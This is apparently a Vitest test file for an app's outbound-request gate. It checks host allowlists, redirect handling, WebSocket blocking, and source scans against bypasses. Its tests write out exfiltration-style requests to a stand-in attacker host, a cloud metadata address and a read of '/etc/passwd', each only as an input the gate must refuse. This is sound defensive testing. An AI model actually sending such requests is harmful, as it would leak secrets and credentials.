import { readdirSync, readFileSync } from "node:fs";
import { IncomingMessage } from "node:http";
import { Socket } from "node:net";
import { dirname, join, relative } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

/**
 * The gate (D151). The platform's fetch is a stand-in web here, put in place before the gate is loaded (it keeps the
 * fetch it finds): each test loads the gate afresh.
 */

type Egress = typeof import("./egress.ts");

/** A web of pages and redirects: what each address answers, and every address asked. */
function standInWeb(pages: Record<string, string>) {
  const asked: string[] = [];
  const web = async (input: string | URL | Request) => {
    const url = input instanceof Request ? input.url : String(input);
    asked.push(url);
    const page = pages[url];
    if (page === undefined) return new Response("no", { status: 404 });
    if (page.startsWith("->")) return new Response(null, { status: 302, headers: { location: page.slice(2) } });
    return new Response(page);
  };
  return { web, asked };
}

let egress: Egress;
let asked: string[];
let logged: string[];
const realFetch = globalThis.fetch;
const realWebSocket = globalThis.WebSocket;

async function loadGate(pages: Record<string, string>): Promise<void> {
  const stand = standInWeb(pages);
  asked = stand.asked;
  globalThis.fetch = stand.web as typeof fetch;
  vi.resetModules();
  egress = await import("./egress.ts");
}

const learnerRequest = () => new IncomingMessage(new Socket());

beforeEach(() => {
  logged = [];
  vi.spyOn(console, "error").mockImplementation((line: string) => void logged.push(line));
});

afterEach(() => {
  globalThis.fetch = realFetch;
  globalThis.WebSocket = realWebSocket;
  vi.restoreAllMocks();
});

describe("the gate", () => {
  it("refuses a host its reason doesn't allow, and says so in the log", async () => {
    await loadGate({ "https://api.artic.edu/api/v1/artworks/search?q=x": "{}" });
    await expect(egress.gatedFetch("art", "https://attacker.example/steal?k=1")).rejects.toBeInstanceOf(egress.EgressRefused);
    await expect(egress.gatedFetch("prices", "https://api.artic.edu/")).rejects.toThrow(/isn't on this reason's list/);
    // The art hosts are reached over https only.
    await expect(egress.gatedFetch("art", "http://api.artic.edu/api/v1/artworks")).rejects.toThrow(/http: isn't allowed/);
    expect(asked).toEqual([]);
    expect(logged.join("\n")).toContain("refused a art request to attacker.example");
    expect(await (await egress.gatedFetch("art", "https://api.artic.edu/api/v1/artworks/search?q=x")).text()).toBe("{}");
  });

  it("refuses a request without a reason", async () => {
    await loadGate({ "https://api.artic.edu/": "{}" });
    await expect(egress.gatedFetch(undefined as unknown as "art", "https://api.artic.edu/")).rejects.toThrow(/no reason given/);
    await expect(egress.gatedFetch("anything" as unknown as "art", "https://api.artic.edu/")).rejects.toThrow(/no reason given/);
    expect(asked).toEqual([]);
  });

  it("fetches a learner's link only with the learner's request in hand: never for a job a model drives", async () => {
    await loadGate({});
    const page = Object.assign(async () => new Response("the page"), { loopback: false });
    // A job (a lesson being built, a reply being written) has no request of the learner's.
    await expect(egress.gatedFetch("learner_link" as unknown as "art", "https://example.org/")).rejects.toThrow(/learner's own request/);
    expect(() => egress.learnerLinkFetch(undefined as unknown as IncomingMessage, page)).toThrow(egress.EgressRefused);
    expect(() => egress.learnerLinkFetch({ url: "/api/library", method: "POST" } as IncomingMessage, page)).toThrow(/not called from a learner's request/);
    // From a route: the page, and only over the web.
    const fromRoute = egress.learnerLinkFetch(learnerRequest(), page);
    expect(await (await fromRoute("https://example.org/a")).text()).toBe("the page");
    expect(() => fromRoute("file:///etc/passwd")).toThrow(/not a web address/);
  });

  it("follows an art host's redirect on the same host, and refuses one to another host", async () => {
    await loadGate({
      "https://api.artic.edu/old": "->/new",
      "https://api.artic.edu/new": "moved here",
      "https://upload.wikimedia.org/a.jpg": "->https://attacker.example/a.jpg",
      // Even to another host on the list: a host can't send the gateway on.
      "https://commons.wikimedia.org/w/api.php": "->https://en.wikipedia.org/w/api.php",
    });
    expect(await (await egress.gatedFetch("art", "https://api.artic.edu/old")).text()).toBe("moved here");
    await expect(egress.gatedFetch("art", "https://upload.wikimedia.org/a.jpg")).rejects.toThrow(/redirect from upload.wikimedia.org to another host/);
    await expect(egress.gatedFetch("art", "https://commons.wikimedia.org/w/api.php")).rejects.toThrow(/to another host/);
    expect(asked).not.toContain("https://attacker.example/a.jpg");
    expect(asked).not.toContain("https://en.wikipedia.org/w/api.php");
    // An image asked for with no redirects at all.
    await expect(egress.gatedFetch("art", "https://api.artic.edu/old", { redirect: "error" })).rejects.toThrow(/didn't allow/);
  });

  it("reaches this gateway's own address for the phone, once it listens, and nothing else", async () => {
    await loadGate({ "http://127.0.0.1:4321/api/items/1/attempt": "{}" });
    const phone = egress.egressFetch("phone");
    await expect(phone("http://127.0.0.1:4321/api/items/1/attempt")).rejects.toThrow(egress.EgressRefused);
    egress.setGatewayHost("127.0.0.1:4321");
    expect((await phone("http://127.0.0.1:4321/api/items/1/attempt")).ok).toBe(true);
    await expect(phone("http://127.0.0.1:11434/api/tags")).rejects.toThrow(egress.EgressRefused);
  });
});

describe("globalThis.fetch once the gate is in place", () => {
  it("throws for any host but a provider's, and opens no WebSocket", async () => {
    await loadGate({ "https://api.anthropic.com/v1/messages": "{}", "http://127.0.0.1:11434/api/tags": "{}" });
    const remove = egress.installEgressGate(async () => ["api.anthropic.com", "127.0.0.1:11434"]);
    try {
      // What a model might put in a reply, or a page might ask for.
      await expect(fetch("https://attacker.example/?secret=1")).rejects.toThrow(egress.EgressRefused);
      await expect(fetch("http://169.254.169.254/latest/meta-data/")).rejects.toThrow(egress.EgressRefused);
      await expect(fetch("https://api.artic.edu/api/v1/artworks")).rejects.toThrow(/model_provider/);
      expect(() => new WebSocket("wss://attacker.example/")).toThrow(egress.EgressRefused);
      expect(asked).toEqual([]);
      // The model libraries' calls go through.
      expect((await fetch("https://api.anthropic.com/v1/messages", { method: "POST", body: "{}" })).ok).toBe(true);
      expect((await fetch(new Request("http://127.0.0.1:11434/api/tags"))).ok).toBe(true);
    } finally {
      remove();
    }
  });

  it("reaches a provider address the learner typed in Setup only within that request", async () => {
    await loadGate({ "http://192.168.1.20:8080/v1/models": "{}" });
    const remove = egress.installEgressGate(async () => ["api.anthropic.com"]);
    try {
      await expect(fetch("http://192.168.1.20:8080/v1/models")).rejects.toThrow(egress.EgressRefused);
      const listed = await egress.withTypedProviderUrl(learnerRequest(), "http://192.168.1.20:8080/v1", () => fetch("http://192.168.1.20:8080/v1/models"));
      expect(listed.ok).toBe(true);
      await expect(fetch("http://192.168.1.20:8080/v1/models")).rejects.toThrow(egress.EgressRefused);
      expect(() => egress.withTypedProviderUrl({} as IncomingMessage, "http://192.168.1.20:8080/v1", async () => null)).toThrow(egress.EgressRefused);
    } finally {
      remove();
    }
  });
});

describe("the art library's searches", () => {
  it("send a model's words only as a short search, to the art hosts", async () => {
    await loadGate({});
    const { ArtLibrary } = await import("../art/library.ts");
    const sent: string[] = [];
    const museums = (async (input: string | URL | Request) => {
      sent.push(String(input));
      return new Response(JSON.stringify({ data: [], objectIDs: [] }), { headers: { "content-type": "application/json" } });
    }) as typeof fetch;
    const art = new ArtLibrary({} as ConstructorParameters<typeof ArtLibrary>[0], "/nowhere", museums);
    await art.search([`${"word ".repeat(200)}https://attacker.example/x`]);
    expect(sent.length).toBeGreaterThan(0);
    for (const address of sent) {
      expect(egress.ART_HOSTS.has(new URL(address).host)).toBe(true);
      expect(decodeURIComponent(new URL(address).searchParams.get("q") ?? "").length).toBeLessThanOrEqual(200);
    }
    expect(sent.join(" ")).not.toContain("attacker");
  });
});

describe("no way around the gate", () => {
  const src = join(dirname(fileURLToPath(import.meta.url)), "..");
  /** The gateway's own code (not tests; not the verifier, a worker of its own, sandboxed apart: PI3). */
  function sources(dir: string): string[] {
    return readdirSync(dir, { withFileTypes: true }).flatMap((entry) => {
      const path = join(dir, entry.name);
      if (entry.isDirectory()) return entry.name === "verify" ? [] : sources(path);
      return entry.name.endsWith(".ts") && !entry.name.endsWith(".test.ts") ? [path] : [];
    });
  }
  const files = sources(src).map((path) => ({ file: relative(src, path), text: readFileSync(path, "utf8") }));

  /** The lines of code where a pattern appears, outside the files allowed it. */
  function found(pattern: RegExp, allowed: string[]): string[] {
    return files.filter((f) => !allowed.includes(f.file)).flatMap((f) => f.text.split("\n").flatMap((line, i) => (pattern.test(line) && !/^\s*(\/\/|\*)/.test(line) ? [`${f.file}:${i + 1}`] : [])));
  }

  it("calls the platform's fetch nowhere but through the gate", () => {
    expect(found(/(^|[^.#\w])fetch\(/, [])).toEqual([]);
    expect(found(/globalThis\.fetch/, ["net/egress.ts"])).toEqual([]);
  });

  it("makes requests of its own only to fetch a learner's link", () => {
    expect(found(/from "node:(https|tls|dgram)"|from "undici"|new WebSocket\(/, ["library/safe-fetch.ts"])).toEqual([]);
    expect(found(/import \{[^}]*\b(request|get)\b[^}]*\} from "node:http"/, ["library/safe-fetch.ts"])).toEqual([]);
    expect(found(/\bwebFetch\b/, ["library/safe-fetch.ts", "net/egress.ts"])).toEqual([]);
  });
});
